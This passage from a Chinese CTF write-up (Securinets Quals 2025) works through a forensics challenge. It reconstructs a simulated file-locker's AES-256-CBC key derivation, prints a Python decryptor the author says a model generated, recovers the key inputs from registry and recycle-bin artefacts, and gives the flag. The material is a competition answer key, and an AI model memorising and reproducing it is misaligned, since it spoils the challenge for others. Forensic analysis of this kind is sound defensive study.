>   - 以 PLAINTEXTKEYBLOB 格式构造密钥导入数据：
>     - bType = 8 (PLAINTEXTKEYBLOB), bVersion = 2, aiKeyAlg = 26128 (CALG_AES_256), dwKeyLen = 32, 后接 32 字节 Key。
>     - CryptImportKey 导入 AES-256 密钥。
>   - CryptSetKeyParam(KP_MODE, 1) 设置模式为 CBC。
>   - CryptSetKeyParam(KP_IV, IV) 设置 16 字节初始向量。
>   - 为输出分配 Size_1 + 32 空间，调用 CryptEncrypt(…, Final=true, …) 完成填充与加密。
>   - 默认填充为 PKCS#7（未显式设置 KP_PADDING，沿用默认）。
> - 文件输出
>   - 将密文写回同目录 “to_encrypt.txt.enc”。
> - 错误提示
>   - “SHA256 failed” 来自 sha256_buf 失败。
>   - “Encryption failed” 来自 aes256_encrypt_simple 失败。
>   - 找不到目标明文文件会提示并退出。
>
> 已通过反编译 main、sha256_buf、aes256_encrypt_simple 以及注册表读取和文件读取函数，结合 API 引用确认数据流、算法、模式与参数设置，逻辑已彻底厘清：AES-256-CBC，Key/IV 均由 SHA-256(argv[1]|computername|secret_part) 派生，IV 为摘要前 16 字节，填充为 PKCS#7。

然后接着让大模型生成对应的解密脚本：

python

```python
1#!/usr/bin/env python3
2# -*- coding: utf-8 -*-
3"""
4Decryptor for locker_sim.exe output (to_encrypt.txt.enc)
5Scheme reconstructed from reverse engineering:
6- payload = "password|computer_name|secret_part"
7- H = SHA256(payload bytes, UTF-8)
8- AES-256-CBC with:
9    * key = H (32 bytes)
10    * iv  = H[:16]
11- Padding: PKCS#7
12Fill the parameters below and run the script.
13Dependencies: pip install pycryptodome
14"""
15
16import hashlib
17from typing import Optional
18
19try:
20    from Crypto.Cipher import AES
21    from Crypto.Util.Padding import unpad
22except ImportError:
23    raise SystemExit("Missing dependency: pycryptodome. Install with: pip install pycryptodome")
24
25# ===== Fill these parameters =====
26PASSWORD: str = ""          # 原程序的 argv[1]，你的口令或标识
27COMPUTER_NAME: str = ""     # 目标主机的计算机名（注册表读取的值，失败时程序使用 'UNKNOWN_HOST'）
28SECRET_PART: str = ""       # secret_part.txt 的内容；若未知则留空字符串
29INPUT_ENC_PATH: str = "to_encrypt.txt.enc" # 加密文件路径，如 'to_encrypt.txt.enc'
30OUTPUT_DEC_PATH: str = "to_encrypt.txt"    # 解密输出路径，如 'to_encrypt.txt'
31# ================================
32
33def derive_key_iv(password: str, computer_name: str, secret_part: str) -> tuple[bytes, bytes]:
34    """
35    Replicates: payload = "%s|%s|%s" and SHA256 over the resulting C string bytes
36    In C, empty secret_part still yields trailing '|'.
37    """
38    payload = f"{password}|{computer_name}|{secret_part}"
39    h = hashlib.sha256(payload.encode("utf-8")).digest()
40    key = h
41    iv = h[:16]
42    return key, iv
43
44def read_file_bytes(path: str) -> bytes:
45    with open(path, "rb") as f:
46        return f.read()
47
48def write_file_bytes(path: str, data: bytes) -> None:
49    with open(path, "wb") as f:
50        f.write(data)
51
52def decrypt_file(
53    input_path: str,
54    output_path: str,
55    password: str,
56    computer_name: str,
57    secret_part: str
58) -> Optional[str]:
59    """
60    Decrypt input_path using derived key/iv and write plaintext to output_path.
61    Returns None on success, or error message string on failure.
62    """
63    if not input_path or not output_path:
64        return "Please set INPUT_ENC_PATH and OUTPUT_DEC_PATH."
65
66    # Basic sanity checks mirroring original behavior assumptions
67    if password == "":
68        return "PASSWORD is empty. Please fill it."
69    if computer_name == "":
70        return "COMPUTER_NAME is empty. Use the actual host name or 'UNKNOWN_HOST'."
71
72    try:
73        ciphertext = read_file_bytes(input_path)
74    except Exception as e:
75        return f"Failed to read input file: {e}"
76
77    key, iv = derive_key_iv(password, computer_name, secret_part)
78
79    try:
80        cipher = AES.new(key, AES.MODE_CBC, iv)
81        plaintext_padded = cipher.decrypt(ciphertext)
82        plaintext = unpad(plaintext_padded, block_size=16, style="pkcs7")
83    except ValueError as e:
84        # Typically raised on bad padding -> wrong parameters or corrupt file
85        return f"Decryption failed (padding/key/iv mismatch): {e}"
86    except Exception as e:
87        return f"Decryption error: {e}"
88
89    try:
90        write_file_bytes(output_path, plaintext)
91    except Exception as e:
92        return f"Failed to write output file: {e}"
93
94    return None
95
96if __name__ == "__main__":
97    err = decrypt_file(INPUT_ENC_PATH, OUTPUT_DEC_PATH, PASSWORD, COMPUTER_NAME, SECRET_PART)
98    if err:
99        print(err)
100    else:
101        print(f"Decryption succeeded. Output written to: {OUTPUT_DEC_PATH}")
```

第 1 个参数在前面找到了，是 `hmmisitreallyts`

接下来要寻找计算机名，由于在内存镜像中没找到，因此直接去磁盘镜像读注册表

在 `HKEY_LOCAL_MACHINE\SYSTEM\ControlSet001\Control\ComputerName\ComputerName` 找到计算机名 `RAGDOLLF-F9AC5A`

![SecurinetsCTFQuals2025-13](./images/13.webp)

因此第 2 个参数是 `RAGDOLLF-F9AC5A`

前面提到过 “secret_part.txt” 在被读取后立即被删除，所以这个文件可以去回收站中寻找

![SecurinetsCTFQuals2025-14](./images/14.webp)

最后在 `[root]\RECYCLER\S-1-5-21-682003330-706699826-1417001333-1003\Dc1.txt` 中找到第 3 个参数，是 `sigmadroid`

把这 3 个参数填入解密脚本，解密后得到以下内容：

text

```
1Vm14U1MxWXlSblJWYkd4VVltdEtjRmxzV2xwa01XdzJWR3BDYkdKSGREWlZNakUwV1ZaYU5sVnViRnBOYWtaWVdXMHhSMWRXVW5GUmJYQnBZbGhTTlZkWGVHdFpWVEZIVVdwYVVGWkhjems9
```

用 CyberChef bake 几次就出来了：[From Base64, 4 more - CyberChef](https://gchq.github.io/CyberChef/#recipe=From_Base64('A-Za-z0-9%2B/%3D',true,false)From_Base64('A-Za-z0-9%2B/%3D',true,false)From_Base64('A-Za-z0-9%2B/%3D',true,false)From_Base64('A-Za-z0-9%2B/%3D',true,false)From_Base64('A-Za-z0-9%2B/%3D',true,false)&input=Vm0xNFUxTXhXWGxTYmxKV1lrZDRWVmx0ZEV0alJteHpWMnh3YTAxWGR6SldSM0JEWWtkS1NHUkVXbFpOYWtVd1YxWmFZVTVzVm5WaVJuQk9ZV3RhV1ZkWE1IaFNNV1JYVlc1R1VtSllRbkJaYkdoVFRsWmtXR1ZIZEZwV1ZFWklWVmR3WVZWR1draGplbXM5)

### FLAG

flag

```
🚩Securinets{screen+registry+mft??}
```
